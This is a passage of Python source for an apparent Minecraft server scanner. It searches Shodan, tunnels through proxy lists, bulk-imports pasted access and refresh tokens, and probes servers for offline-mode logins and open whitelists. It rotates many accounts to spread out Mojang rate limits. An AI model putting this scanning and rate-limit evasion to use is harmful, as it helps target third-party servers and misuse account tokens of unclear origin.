            minecraft_join_server(account, server_hash, verify=False)
            return account
        except urllib.error.HTTPError as exc:
            detail = _mojang_http_error_detail(exc)
            if exc.code in (403, 429):
                # Mojang signals sessionserver throttling with a bare 403.
                if rate_attempts < retries:
                    rate_attempts += 1
                    time.sleep(cooldown)
                    continue
                raise MinecraftSessionError(
                    f"Mojang sessionserver rate limited join (HTTP {exc.code})"
                    + (f": {detail}" if detail else "")
                )
            if exc.code == 401:
                if refreshed_once:
                    raise MinecraftSessionError(
                        f"Session token rejected by Mojang HTTP {exc.code}"
                        + (f": {detail}" if detail else ""))
                try:
                    refreshed = refresh_minecraft_account(account)
                except Exception:
                    refreshed = None
                if not refreshed:
                    raise MinecraftSessionError(
                        f"Session token rejected by Mojang HTTP {exc.code}"
                        + (f": {detail}" if detail else ""))
                account = refreshed
                refreshed_once = True
                continue
            raise
        except MinecraftSessionError:
            raise

# ==================== PROXIES ====================

def parse_proxy_line(line):
    """
    Parse one proxy line.
      ip:port:user:pass        -> SOCKS5 (with username/password auth)
      ip:port                  -> HTTP proxy (CONNECT tunnel)
      socks5:// or http:// prefix is also accepted.
    Returns a dict or None.
    """
    line = (line or "").strip()
    if not line:
        return None
    low = line.lower()
    proxy_type = None
    if low.startswith("socks5://"):
        proxy_type = "socks5"
        line = line[len("socks5://"):]
    elif low.startswith("http://"):
        proxy_type = "http"
        line = line[len("http://"):]
    elif low.startswith("socks4://"):
        proxy_type = "socks5"
        line = line[len("socks4://"):]
    parts = line.split(":")
    if len(parts) == 4:
        host, port, user, password = parts
        try:
            port = int(port)
        except ValueError:
            return None
        if not host or not (0 < port < 65536):
            return None
        return {
            "host": host,
            "port": port,
            "user": user,
            "password": password,
            "type": proxy_type or "socks5",
            "working": None,
            "message": "",
            "last_tested": 0
        }
    if len(parts) == 2:
        host, port = parts
        try:
            port = int(port)
        except ValueError:
            return None
        if not host or not (0 < port < 65536):
            return None
        return {
            "host": host,
            "port": port,
            "user": "",
            "password": "",
            "type": proxy_type or "http",
            "working": None,
            "message": "",
            "last_tested": 0
        }
    return None

def load_proxies():
    if not os.path.exists(PROXIES_FILE):
        return []
    try:
        with open(PROXIES_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, list) else []
    except Exception:
        return []

def save_proxies(proxies):
    try:
        with open(PROXIES_FILE, "w", encoding="utf-8") as f:
            json.dump(proxies, f, indent=2)
    except Exception:
        pass

def get_working_proxies():
    """
    Return proxies usable for scanning. Prefers proxies that passed a test;
    if none have been tested yet, returns the untested ones so scans can run
    without requiring a full pre-test of the list.
    """
    proxies = load_proxies()
    usable = [p for p in proxies if p.get("working") is not False]
    working = [p for p in usable if p.get("working") is True]
    return working or usable

def proxy_display(p):
    base = f"{p.get('host')}:{p.get('port')}"
    if p.get("user"):
        base += f":{p.get('user')}"
    return base

def _socks5_connect(sock, proxy, target_host, target_port):
    # Greeting: SOCKS5, offer no-auth (0x00) AND username/password (0x02) so
    # proxies that only accept one of them don't reply "no acceptable method".
    sock.sendall(bytes([0x05, 0x02, 0x00, 0x02]))
    resp = recv_exact(sock, 2)
    if len(resp) != 2 or resp[0] != 0x05:
        raise ConnectionError("Bad SOCKS5 greeting response")
    if resp[1] == 0x02:
        user = (proxy.get("user") or "").encode("utf-8")
        password = (proxy.get("password") or "").encode("utf-8")
        if len(user) > 255 or len(password) > 255:
            raise ValueError("Proxy credentials too long")
        sock.sendall(bytes([0x01, len(user)]) + user + bytes([len(password)]) + password)
        auth = recv_exact(sock, 2)
        if len(auth) != 2 or auth[1] != 0x00:
            raise ConnectionError("SOCKS5 auth rejected")
    elif resp[1] == 0x00:
        pass  # no-auth accepted
    else:
        raise ConnectionError(f"SOCKS5 no acceptable auth method ({resp[1]})")
    host_bytes = target_host.encode("utf-8")
    if len(host_bytes) > 255:
        raise ValueError("Proxy target host too long")
    req = bytes([0x05, 0x01, 0x00, 0x03, len(host_bytes)]) + host_bytes + struct.pack(">H", target_port)
    sock.sendall(req)
    rep = recv_exact(sock, 4)
    if len(rep) != 4 or rep[0] != 0x05 or rep[1] != 0x00:
        code = rep[1] if len(rep) > 1 else -1
        raise ConnectionError(f"SOCKS5 connect failed (code {code})")
    atyp = rep[3]
    if atyp == 0x01:
        recv_exact(sock, 4)
    elif atyp == 0x04:
        recv_exact(sock, 16)
    elif atyp == 0x03:
        n = recv_exact(sock, 1)[0]
        recv_exact(sock, n)
    recv_exact(sock, 2)

def _http_connect(sock, proxy, target_host, target_port):
    authority = f"{target_host}:{target_port}"
    headers = [
        f"CONNECT {authority} HTTP/1.1",
        f"Host: {authority}",
        "Proxy-Connection: Keep-Alive",
        "User-Agent: MC-Scanner",
    ]
    user = proxy.get("user") or ""
    password = proxy.get("password") or ""
    if user:
        token = base64.b64encode(f"{user}:{password}".encode("utf-8")).decode("ascii")
        headers.append(f"Proxy-Authorization: Basic {token}")
    req = ("\r\n".join(headers) + "\r\n\r\n").encode("utf-8")
    sock.sendall(req)
    data = b""
    while b"\r\n\r\n" not in data:
        if len(data) >= MAX_PROXY_HEADER_BYTES:
            raise ValueError("Proxy response headers too large")
        chunk = sock.recv(min(4096, MAX_PROXY_HEADER_BYTES - len(data)))
        if not chunk:
            raise ConnectionError("Proxy closed during CONNECT")
        data += chunk
    head = data.split(b"\r\n", 1)[0].decode("utf-8", errors="ignore")
    m = re.search(r"\s(\d{3})\s", head)
    code = int(m.group(1)) if m else 0
    if code not in (200, 201):
        raise ConnectionError(f"HTTP proxy CONNECT failed ({head.strip()})")

def create_proxied_connection(proxy, target_host, target_port, timeout=6):
    """
    Connect to (target_host, target_port) through the proxy. Tries the proxy's
    configured type first, then the other type as a fallback (handles lists that
    mix up SOCKS5 and HTTP entries).
    """
    primary = (proxy.get("type") or "http").lower()
    if primary == "socks5":
        order = ("socks5", "http")
    else:
        order = ("http", "socks5")
    last_err = None
    for ptype in order:
        sock = None
        try:
            sock = socket.create_connection((proxy.get("host"), proxy.get("port")), timeout=timeout)
            sock.settimeout(timeout)
            if ptype == "socks5":
                _socks5_connect(sock, proxy, target_host, target_port)
            else:
                _http_connect(sock, proxy, target_host, target_port)
            return sock
        except Exception as exc:
            last_err = exc
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass
    raise ConnectionError(str(last_err))

def open_connection(host, port, proxy=None, timeout=6):
    """Open a TCP connection to (host, port), optionally through a proxy."""
    if proxy:
        sock = create_proxied_connection(proxy, host, port, timeout=timeout)
    else:
        # Most entries are IPv4 literals. Avoid getaddrinfo()/DNS for them.
        try:
            addr = ipaddress.IPv4Address(host)
        except Exception:
            addr = None
        if addr is None:
            sock = socket.create_connection((host, port), timeout=timeout)
        else:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            try:
                sock.connect((str(addr), port))
            except Exception:
                try:
                    sock.close()
                except Exception:
                    pass
                raise
    try:
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass
    return sock

def test_proxy(proxy, target_host=PROXY_TEST_HOST, target_port=PROXY_TEST_PORT, timeout=6):
    try:
        sock = create_proxied_connection(proxy, target_host, target_port, timeout=timeout)
        try:
            sock.close()
        except Exception:
            pass
        return True, "OK"
    except Exception as exc:
        return False, str(exc)[:80]

def probe_proxies_async(proxies, callback, progress_cb=None):
    """Test each proxy in parallel, updating its 'working' flag, then save."""
    if not proxies:
        return
    total = len(proxies)
    lock = threading.Lock()
    counter = {"done": 0}

    def worker():
        with ThreadPoolExecutor(max_workers=min(100, max(1, total))) as executor:
            future_to_proxy = {}
            for p in proxies:
                future_to_proxy[executor.submit(_probe_proxy_worker, p)] = p
            for fut in as_completed(future_to_proxy):
                p = future_to_proxy[fut]
                try:
                    ok, msg = fut.result()
                except Exception as exc:
                    p["working"] = False
                    p["message"] = str(exc)[:80]
                    p["last_tested"] = time.time()
                    ok, msg = False, p["message"]
                try:
                    callback(p, ok, msg)
                except Exception:
                    pass
                with lock:
                    counter["done"] += 1
                    done = counter["done"]
                if progress_cb:
                    try:
                        progress_cb(done, total)
                    except Exception:
                        pass
        save_proxies(proxies)

    threading.Thread(target=worker, daemon=True).start()

def _probe_proxy_worker(p):
    ok, msg = test_proxy(p)
    p["working"] = ok
    p["message"] = msg
    p["last_tested"] = time.time()
    return ok, msg

# ==================== TOKEN IMPORT / PROBE ====================

def decode_jwt_payload(token):
    try:
        parts = token.split(".")
        if len(parts) < 2:
            return None
        payload = parts[1]
        pad = "=" * (-len(payload) % 4)
        raw = base64.urlsafe_b64decode(payload + pad)
        return json.loads(raw.decode("utf-8"))
    except Exception:
        return None

def extract_jwt_account(token):
    """Decode a JWT MC access token into an account dict, or None."""
    payload = decode_jwt_payload(token)
    if not payload:
        return None
    pfd = payload.get("pfd") or []
    name = ""
    profile_id = ""
    for entry in pfd:
        if entry.get("type") == "mc":
            name = entry.get("name") or ""
            profile_id = entry.get("id") or ""
            break
    if not profile_id:
        profile_id = ((payload.get("profiles") or {}).get("mc")) or ""
    if not profile_id:
        return None
    return {
        "name": name,
        "uuid": profile_id.replace("-", "").lower(),
        "access_token": token,
        "refresh_token": "",
        "msa_client_id": "",
        "xuid": payload.get("xuid", ""),
        "token_source": "JWT access token",
        "source": "token import",
        "imported_at": time.time()
    }

def import_tokens_from_text(text):
    """
    Import access / refresh tokens from pasted text.
      - username:M.C...   -> MSA refresh token (Artifacts)
      - M.C...            -> MSA refresh token (no name)
      - eyJ... (JWT)      -> Minecraft access token
    Returns a list of account dicts (deduped, not yet saved).
    """
    imported = []
    seen = set()
    nameless = 0
    for raw_line in (text or "").splitlines():
        line = raw_line.strip()
        if not line:
            continue
        # Accept both the documented refresh-token form and the common
        # USERNAME:ACCESS_TOKEN export form.  Keep the username because it is
        # required when building the login-start packet.
        m = re.match(r'^([A-Za-z0-9_]{1,16}):(.+)$', line)
        if m:
            name, supplied_token = m.group(1), m.group(2).strip()
            if not supplied_token:
                continue
            is_refresh = supplied_token.startswith("M.")
            key = ("refresh" if is_refresh else "access", supplied_token)
            if key in seen:
                continue
            seen.add(key)
            if is_refresh:
                imported.append({"name": name, "uuid": "", "access_token": "",
                    "refresh_token": supplied_token, "msa_client_id": "00000000402b5328",
                    "token_source": "MSA refresh token", "source": "token import",
                    "imported_at": time.time()})
            else:
                imported.append({"name": name, "uuid": "", "access_token": supplied_token,
                    "refresh_token": "", "msa_client_id": "", "token_source": "username:token",
                    "source": "token import", "imported_at": time.time()})
            continue
        m2 = re.match(r'^(M\.[A-Za-z0-9_.!*\-]+)$', line)
        if m2:
            refresh_token = m2.group(1)
            key = ("refresh", refresh_token)
            if key in seen:
                continue
            seen.add(key)
            nameless += 1
            imported.append({
                "name": f"token-{nameless}",
                "uuid": "",
                "access_token": "",
                "refresh_token": refresh_token,
                "msa_client_id": "00000000402b5328",
                "token_source": "MSA refresh token",
                "source": "token import",
                "imported_at": time.time()
            })
            continue
        if line.startswith("eyJ"):
            account = extract_jwt_account(line)
            if account:
                key = ("access", account.get("access_token"))
                if key in seen:
                    continue
                seen.add(key)
                imported.append(account)
            continue
    return imported

def probe_account_refresh(a):
    try:
        refreshed = refresh_minecraft_account(a)
    except Exception as exc:
        return a, False, f"refresh failed ({str(exc)[:60]})"
    if not refreshed:
        return a, False, "refresh produced no token"
    return refreshed, True, "OK (refreshed)"

def probe_account(account):
    """
    Test one account and enrich it if possible.
    Returns (account, ok, message).
    """
    a = dict(account)
    try:
        if a.get("access_token"):
            req = urllib.request.Request(
                "https://api.minecraftservices.com/minecraft/profile",
                headers={"Authorization": "Bearer " + a["access_token"], "User-Agent": "MC-Scanner"}
            )
            try:
                with urllib.request.urlopen(req, timeout=12) as resp:
                    if resp.status == 200:
                        profile = json.loads(resp.read().decode("utf-8"))
                        a["uuid"] = (profile.get("id") or a.get("uuid") or "").replace("-", "").lower()
                        a["name"] = profile.get("name") or a.get("name") or ""
                        a["token_source"] = "JWT access token"
                        return a, True, "OK"
                    return a, False, f"HTTP {resp.status}"
            except urllib.error.HTTPError as exc:
                if exc.code in (401, 403):
                    if a.get("refresh_token"):
                        return probe_account_refresh(a)
                    return a, False, f"token invalid (HTTP {exc.code})"
                try:
                    detail = exc.read().decode("utf-8", errors="replace")[:180]
                except Exception:
                    detail = ""
                return a, False, f"HTTP {exc.code}" + (f": {detail}" if detail else "")
        if a.get("refresh_token"):
            return probe_account_refresh(a)
        return a, False, "no token present"
    except Exception as exc:
        return a, False, str(exc)[:80]

def probe_accounts_async(accounts, callback, progress_cb=None):
    """Probe/enrich a list of accounts in the background, saving results."""
    def worker():
        total = len(accounts)
        done = 0
        updated = []
        for a in accounts:
            acc, ok, msg = probe_account(a)
            if acc.get("uuid"):
                updated.append(acc)
            callback(acc, ok, msg)
            done += 1
            if progress_cb:
                progress_cb(done, total)
        if updated:
            upsert_mc_accounts(updated)
    if accounts:
        threading.Thread(target=worker, daemon=True).start()

def get_all_mc_accounts():
    data = _load_mc_accounts()
    return [a for a in data.get("accounts", []) if a.get("access_token") and a.get("uuid") and a.get("name")]

_ACCOUNT_ROTATION_LOCK = threading.Lock()
_ACCOUNT_ROTATION_IDX = [0]


def next_mc_account(pool=None):
    """Next usable account, round-robin. No active account: every whitelist
    probe takes the next account in rotation so Mojang rate limits spread
    across all stored accounts instead of hammering one."""
    accounts = list(pool) if pool else get_all_mc_accounts()
    accounts = [a for a in accounts if a and a.get("access_token")]
    if not accounts:
        return None
    with _ACCOUNT_ROTATION_LOCK:
        acc = accounts[_ACCOUNT_ROTATION_IDX[0] % len(accounts)]
        _ACCOUNT_ROTATION_IDX[0] += 1
    try:
        return dict(acc)
    except Exception:
        return acc


_ACCOUNT_COOLDOWN_LOCK = threading.Lock()
_ACCOUNT_COOLDOWN_UNTIL = {}     # account key -> monotonic expiry
_ACCOUNT_RATE_STREAK = {}        # account key -> consecutive rate limits


def mark_account_rate_limited(account, cooldown=None):
    """Stop using this account for whitelist probes for a cooldown period.

    Called when Mojang returns a rate-limit response (403/429). The first
    hit cools the account for 120 seconds. If the next login after that
    cooldown is rate-limited again, the account is parked for 10 minutes
    instead. If the 10-minute state is reached a second time (the third
    consecutive rate limit), this returns ``"refresh"`` so the caller can
    refresh the token and retry the login once immediately. A non-rate-limited
    probe resets the streak.
    """
    key = _account_key(account)
    if not key:
        return None
    now = time.monotonic()
    needs_refresh = False
    with _ACCOUNT_COOLDOWN_LOCK:
        prev_until = _ACCOUNT_COOLDOWN_UNTIL.get(key, 0.0)
        streak = _ACCOUNT_RATE_STREAK.get(key, 0)
        if cooldown is None:
            if prev_until > now:
                # Another in-flight probe hit the same limit before the
                # cooldown expired; this is not a post-wait retry, so do not
                # escalate.
                delay = max(float(WHITELIST_ACCOUNT_COOLDOWN),
                            prev_until - now)
            elif streak >= 2:
                delay = float(WHITELIST_ACCOUNT_COOLDOWN_ESCALATED)
                needs_refresh = streak == 2
            elif streak:
                delay = float(WHITELIST_ACCOUNT_COOLDOWN_ESCALATED)
            else:
                delay = float(WHITELIST_ACCOUNT_COOLDOWN)
        else:
            try:
                delay = max(0.0, float(cooldown))
            except Exception:
                return None
        until = now + delay
        if until > prev_until:
            _ACCOUNT_COOLDOWN_UNTIL[key] = until
        if cooldown is None and prev_until <= now:
            _ACCOUNT_RATE_STREAK[key] = streak + 1
    return "refresh" if needs_refresh else None


def refresh_account_for_immediate_retry(account):
    """Refresh a token and clear its rate-limit cooldown for one retry.

    The consecutive-rate-limit streak is kept, so a failed immediate retry
    stays on the 10-minute tier instead of falling back to 120 seconds.
    """
    try:
        refreshed = refresh_minecraft_account(account)
    except Exception:
        refreshed = None
    if not refreshed:
        return None
    key = _account_key(refreshed)
    if key:
        with _ACCOUNT_COOLDOWN_LOCK:
            _ACCOUNT_COOLDOWN_UNTIL.pop(key, None)
        with _WHITELIST_ONLINE_THROTTLE_LOCK:
            _MOJANG_ACCOUNT_NEXT.pop(key, None)
    return refreshed


def reset_account_rate_limit_streak(account):
    """Clear an account's consecutive rate-limit streak after a normal probe.

    Ignored while the account is still cooling, so an in-flight success from
    before the rate limit cannot erase the escalation.
    """
    key = _account_key(account)
    if not key:
        return
    now = time.monotonic()
    with _ACCOUNT_COOLDOWN_LOCK:
        if _ACCOUNT_COOLDOWN_UNTIL.get(key, 0.0) > now:
            return
        _ACCOUNT_RATE_STREAK.pop(key, None)


def account_rate_limit_remaining(account):
    """Seconds before this account may be used again (0 when ready)."""
    key = _account_key(account)
    if not key:
        return 0.0
    with _ACCOUNT_COOLDOWN_LOCK:
        return max(0.0, _ACCOUNT_COOLDOWN_UNTIL.get(key, 0.0) - time.monotonic())


def account_mojang_remaining(account):
    """Seconds before this account may contact Mojang again (0 when ready)."""
    key = _account_key(account)
    if not key:
        return 0.0
    with _WHITELIST_ONLINE_THROTTLE_LOCK:
        return max(0.0, _MOJANG_ACCOUNT_NEXT.get(key, 0.0) - time.monotonic())


def clear_account_rate_limits():
    """Forget all account cooldowns (used by tests/manual resets)."""
    with _ACCOUNT_COOLDOWN_LOCK:
        _ACCOUNT_COOLDOWN_UNTIL.clear()
        _ACCOUNT_RATE_STREAK.clear()
    with _WHITELIST_ONLINE_THROTTLE_LOCK:
        _MOJANG_ACCOUNT_NEXT.clear()
        _MOJANG_GLOBAL_NEXT[0] = 0.0


def wait_for_whitelist_account(accounts, skip_keys=None, stop_event=None):
    """Return the accounts that are ready for a whitelist probe.

    Accounts in `skip_keys` (already tried for this server) are ignored.
    An account is ready only when both its rate-limit cooldown and its
    20-second Mojang timer have expired. While every remaining candidate is
    cooling, this blocks and sleeps until at least one becomes available;
    the caller cannot know whether the next server is cracked until it
    connects, so it must wait for a usable account either way. Returns []
    only when no candidate accounts remain at all, or when `stop_event` is
    set while waiting.
    """
    while True:
        candidates = []
        for acc in accounts or []:
            if not acc or not acc.get("access_token"):
                continue
            if skip_keys and _account_key(acc) in skip_keys:
                continue
            candidates.append(acc)
        if not candidates:
            return []
        remaining = [
            (acc, max(account_rate_limit_remaining(acc),
                      account_mojang_remaining(acc)))
            for acc in candidates]
        ready = [acc for acc, left in remaining if left <= 0]
        if ready:
            return ready
        delay = max(0.05, min(left for _, left in remaining))
        if stop_event is not None:
            if stop_event.wait(delay):
                return []
        else:
            time.sleep(delay)

def read_mc_byte_array_from_bytes(buf, pos):
    length, pos = read_varint_from_bytes(buf, pos)
    end = pos + length
    if end > len(buf):
        raise ValueError("Byte array length outside buffer")
    return buf[pos:end], end

def _extract_ip_port_from_text(s):
    m = re.search(r'([0-9a-zA-Z\.\-]+):([0-9]{1,5})', s.strip())
    if not m:
        return None
    return f"{m.group(1)}:{int(m.group(2))}"

def load_ignore_set():
    s = set()
    if os.path.exists(IGNORE_FILE):
        with open(IGNORE_FILE, "r", encoding="utf-8") as f:
            for line in f:
                ip_port = _extract_ip_port_from_text(line)
                if ip_port:
                    s.add(ip_port)
    return s

IGNORE_SET = load_ignore_set()

def is_ignored(ip_port):
    return ip_port in IGNORE_SET

def refresh_ignore_set(ip_port_added=None):  #
    global IGNORE_SET
    if ip_port_added:
        IGNORE_SET.add(ip_port_added)
    else:
        IGNORE_SET = load_ignore_set()

# ========================================

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def ask_yes_no(prompt):
    return input(f"{prompt} (y/n): ").strip().lower().startswith('y')

def sanitize_query_for_filename(query):
    return re.sub(r'[^a-zA-Z0-9]+', '_', query.strip().lower()).strip('_')

def is_valid_ip_port(entry):
    return re.match(r"^\d{1,3}(\.\d{1,3}){3}:\d{1,5}$", entry)


def strict_ip_port(value):
    """Bare 'ip:port' or None.

    Unlike get_ip_only(), which extracts a valid-looking prefix from free
    text, this rejects anything that is not exactly an ip:port -- so junk
    (including SQL-ish payloads) can never become a DB key.
    """
    try:
        text = str(value or "").strip()
    except Exception:
        return None
    return text if is_valid_ip_port(text) else None

def get_ip_only(line_or_ip):  #
    if " |" in line_or_ip:
        line_or_ip = line_or_ip.split(" |")[0]
    return _extract_ip_port_from_text(line_or_ip) or line_or_ip

# Common formatter so all tabs show exactly the same line format
def format_result_line(ip_port, motd, players_online, players_max, version):  #
    try:
        online = str(max(0, min(int(players_online), MAX_COUNTED_PLAYERS)))
    except Exception:
        # Keep placeholders like the Shodan "N/A" path, but never emit
        # server-controlled control characters.
        online = display_text(players_online, 16) or "0"
    try:
        maximum = str(max(0, min(int(players_max), MAX_COUNTED_PLAYERS)))
    except Exception:
        maximum = display_text(players_max, 16) or "0"
    safe_version = display_text(version, MAX_VERSION_CHARS)
    safe_motd = display_text(motd, MAX_MOTD_CHARS)
    return (f"{ip_port} | MOTD: {safe_motd} | "
            f"Players: {online}/{maximum} | Version: {safe_version}")

# Sorting helpers for Treeviews
def _players_key(val):  # "6/73" -> 6
    try:
        return int(str(val).split("/", 1)[0])
    except:
        return -1

def _ip_key(val):  # "a.b.c.d:port" -> (a,b,c,d,port)
    s = str(val)
    try:
        host, port = s.split(":")
        port = int(port)
    except:
        host, port = s, 0
    parts = host.split(".")
    if len(parts) == 4 and all(p.isdigit() for p in parts):
        try:
            return tuple(int(p) for p in parts) + (port,)
        except:
            return (0, 0, 0, 0, port)
    return (999, 999, 999, 999, str(host), port)

def _version_key(val):  # "1.21.1" -> (1,21,1)
    t = []
    for token in str(val).strip().split("."):
        if token.isdigit():
            t.append(int(token))
        else:
            nums = re.findall(r'\d+', token)
            t.extend(int(n) for n in nums) if nums else t.append(0)
    return tuple(t) if t else (0,)

def make_tree_sortable(tree, column_key_funcs):  #
    """Qt port: delegate header sorting to the ResultTable (custom keys)."""
    try:
        make_table_sortable(tree, column_key_funcs)
    except Exception:
        pass


# Robust parser for "IP | MOTD: ... | Players: x/y | Version: ..."
def parse_formatted_line(line):  #
    ip = get_ip_only(line)
    motd = ""
    players = ""
    version = ""
    try:
        m_motd = re.search(r"\bMOTD:\s*(.*?)\s*\|\s*Players:", line)
        if m_motd:
            motd = m_motd.group(1).strip()
        m_pl = re.search(r"\bPlayers:\s*([^|]+)", line)
        if m_pl:
            players = m_pl.group(1).strip()
        m_ver = re.search(r"\bVersion:\s*(.*)$", line)
        if m_ver:
            version = m_ver.group(1).strip()
    except:
        pass
    return ip, motd, players, version

def collect_version_options(rows):
    versions = []
    seen = set()
    for row in rows or []:
        version = ""
        if isinstance(row, dict):
            version = row.get("version", "")
        elif isinstance(row, (list, tuple)) and len(row) >= 4:
            version = row[3]
        version = sanitize_motd(version)
        if not version or version.upper() == "N/A":
            continue
        key = version.lower()
        if key in seen:
            continue
        seen.add(key)
        versions.append(version)
    versions.sort(key=_version_key)
    return ["All versions"] + versions

def version_filter_allows(version, selected):
    selected = (selected or "All versions").strip()
    if not selected or selected.lower() == "all versions":
        return True
    version_norm = sanitize_motd(version).lower()
    selected_norm = sanitize_motd(selected).lower()
    return selected_norm in version_norm or version_norm in selected_norm
    
# C0/C1 controls (except TAB/LF/CR, which are content) plus bidi and
# zero-width formatting characters. U+200C/U+200D (ZWNJ/ZWJ) are kept so
# emoji sequences and scripts that rely on them render correctly.
_DISPLAY_CONTROL_RE = re.compile(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f-\x9f]")
_DISPLAY_BIDI_RE = re.compile(
    r"[\u061c\u180e\u200b\u200e\u200f\u202a-\u202e\u2060-\u206f\ufeff]")


def sanitize_motd(m):
    """Server-reported text -> stored text.

    Storage preserves every character exactly: newlines, tabs, emoji,
    legacy section-sign formatting codes and other control characters are
    all kept. Only the length is capped to bound DB growth. Terminal/UI
    safety is the display layer's job (see display_text); never destroy
    stored data to make a viewer safe.
    """
    m = "" if m is None else str(m)
    return m[:MAX_SANITIZE_INPUT]


def display_text(value, limit=0):
    """Server-controlled text -> safely renderable single-line text.

    Output-only hardening used by CLI/log/GUI rendering. It strips C0/C1
    controls and bidi/zero-width overrides (which a hostile server could
    use for terminal escapes or text spoofing) and collapses whitespace,
    but it must never be used for values written to the database.
    """
    s = "" if value is None else str(value)
    if len(s) > MAX_SANITIZE_INPUT:
        s = s[:MAX_SANITIZE_INPUT]
    s = s.replace("\r\n", "\n").replace("\r", "\n")
    s = _DISPLAY_CONTROL_RE.sub("", s)
    s = _DISPLAY_BIDI_RE.sub("", s)
    s = re.sub(r"\s+", " ", s).strip()
    if limit:
        s = s[:limit]
    return s


def display_multiline(value, limit=0):
    """Like display_text(), but keeps user-authored note line breaks."""
    s = "" if value is None else str(value)
    if len(s) > MAX_SANITIZE_INPUT:
        s = s[:MAX_SANITIZE_INPUT]
    s = s.replace("\r\n", "\n").replace("\r", "\n")
    s = _DISPLAY_CONTROL_RE.sub("", s)
    s = _DISPLAY_BIDI_RE.sub("", s)
    if limit:
        s = s[:limit]
    return s

MC_TRANSLATE_MESSAGES = {
    "multiplayer.disconnect.unverified_username": "Failed to verify username",
    "multiplayer.disconnect.not_whitelisted": "You are not whitelisted on this server",
    "multiplayer.disconnect.banned": "You are banned from this server",
    "multiplayer.disconnect.banned_ip": "Your IP address is banned from this server",
    "multiplayer.disconnect.server_full": "The server is full!",
    "multiplayer.disconnect.generic": "Disconnected",
    "multiplayer.disconnect.kicked": "Kicked by an operator",
    "multiplayer.disconnect.server_shutdown": "Server closed",
    "multiplayer.disconnect.slow_login": "Took too long to log in",
    "multiplayer.disconnect.duplicate_login": "You logged in from another location",
    "multiplayer.disconnect.name_taken": "That name is already taken",
    "multiplayer.disconnect.idling": "You have been idle for too long!",
    "multiplayer.disconnect.flying": "Flying is not enabled on this server",
    "multiplayer.disconnect.requiredTexturePrompt": "This server requires a custom resource pack",
    "multiplayer.requiredTexturePrompt.disconnect": "This server requires a custom resource pack",
    "multiplayer.disconnect.outdated_client": "Outdated client",
    "multiplayer.disconnect.outdated_server": "Outdated server",
    "multiplayer.disconnect.code_of_conduct": "Server requires accepting the Code of Conduct",
    "disconnect.loginFailedInfo.invalidSession": "Invalid session",
    "disconnect.loginFailedInfo.serversUnavailable": "Authentication servers are unavailable",
}

def minecraft_text_component_to_plain(value):
    if value is None:
        return ""
    if isinstance(value, str):
        raw = value.strip()
        if raw.startswith("{") or raw.startswith("["):
            try:
                return minecraft_text_component_to_plain(json.loads(raw))
            except Exception:
                return sanitize_motd(raw)
        return sanitize_motd(raw)
    if isinstance(value, list):
        return sanitize_motd(" ".join(minecraft_text_component_to_plain(v) for v in value))
    if isinstance(value, dict):
        parts = []
        text = value.get("text")
        if text:
            parts.append(str(text))
        translate = value.get("translate")
        if translate:
            key = str(translate)
            translated = MC_TRANSLATE_MESSAGES.get(key)
            if translated is None:
                fallback = value.get("fallback")
                translated = (fallback if isinstance(fallback, str)
                              and fallback else key)
            parts.append(translated)
        if value.get("with"):
            parts.append(" ".join(minecraft_text_component_to_plain(v) for v in value.get("with") or []))
        if value.get("extra"):
            parts.append(" ".join(minecraft_text_component_to_plain(v) for v in value.get("extra") or []))
        return sanitize_motd(" ".join(p for p in parts if p))
    return sanitize_motd(value)

def should_skip_cracked_probe(entry):
    """
    Heuristic skip for proxies/non-standard servers that hang the faux login phase.
    """
    version_raw = (entry.get("version") or "")
    version_norm = version_raw.strip().lower()
    version_plain = sanitize_motd(version_raw).lower()
    if version_norm:
        for key in SKIP_CRACKED_VERSION_KEYWORDS:
            if key in version_norm or key in version_plain:
                return True
    return False


# ==================== SHODAN ====================

def get_user_query():
    user_input = input('\nEnter Shodan Search Query (excluding "minecraft"): ').strip()
    if user_input.lower().startswith("minecraft"):
        user_input = user_input[len("minecraft"):].strip()
    full_query = f"minecraft {user_input}"
    return full_query

def search_shodan(query, api_key):
    if shodan is None:
        raise RuntimeError(
            "Shodan search needs the 'shodan' package (pip install shodan).")
    return shodan.Shodan(api_key).search(query).get('matches', [])


def parse_description_from_raw(data_string):
    desc_match = re.search(r"Description:\s*(.*?)\s*Online Players:", data_string, re.DOTALL)
    return sanitize_motd(desc_match.group(1).strip() if desc_match else "N/A")

def parse_players(data_string):
    match = re.search(r"Online Players:\s*(\d+)\s*Maximum Players:\s*(\d+)", data_string)
    if match:
        return f"{match.group(1)}/{match.group(2)}"
    return "N/A"

def parse_version(data_string):
    match = re.search(r"Version:\s*(.*?)\s*\(", data_string)
    return match.group(1).strip() if match else "N/A"

def save_shodan_results(servers, filepath):
    skipped_ignored = 0
    with open(filepath, "w", encoding="utf-8") as f:
        for server in servers:
            ip = server.get("ip_str")
            port = server.get("port", 25565)
            data = server.get("data", "")

            motd = parse_description_from_raw(data)
            players = parse_players(data)
            version = parse_version(data)
            ip_port = f"{ip}:{port}"

            if is_ignored(ip_port):
                skipped_ignored += 1
                continue
            line = (f"{ip_port} | MOTD: {display_text(motd)} | "
                    f"Players: {display_text(players, 32)} | "
                    f"Version: {display_text(version, MAX_VERSION_CHARS)}")
            f.write(line + "\n")

    if skipped_ignored:
        print(f"Skipped {skipped_ignored} ignored entrie(s).")

def read_servers(file):
    entries = []
    with open(file, 'r', encoding='utf-8') as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            # Try to extract an ip:port anywhere in the line (handles "ip:port" or "ip:port | ..." or noisy lines)
            ip_port = _extract_ip_port_from_text(line)
            if ip_port:
                entries.append(ip_port)
                continue
            # Fallback: split on common separators and look for a token that matches host:port
            tokens = re.split(r"[\s|,;]+", line)
            found = False
            for t in tokens:
                t = t.strip()
                if not t:
                    continue
                m = re.match(r'^([0-9a-zA-Z\.\-]+):([0-9]{1,5})$', t)
                if m:
                    entries.append(f"{m.group(1)}:{int(m.group(2))}")
                    found = True
                    break
            if not found:
                # No valid ip:port found on this line; skip it
                continue
    return entries

def split_host_port(entry):
    match = re.match(r'^([0-9a-zA-Z\.\-]+):([0-9]+)', entry.strip())
    if match:
        return match.group(1), int(match.group(2))
    raise ValueError(f"Invalid entry format: {entry}")

def _probe_cracked_entry(entry):
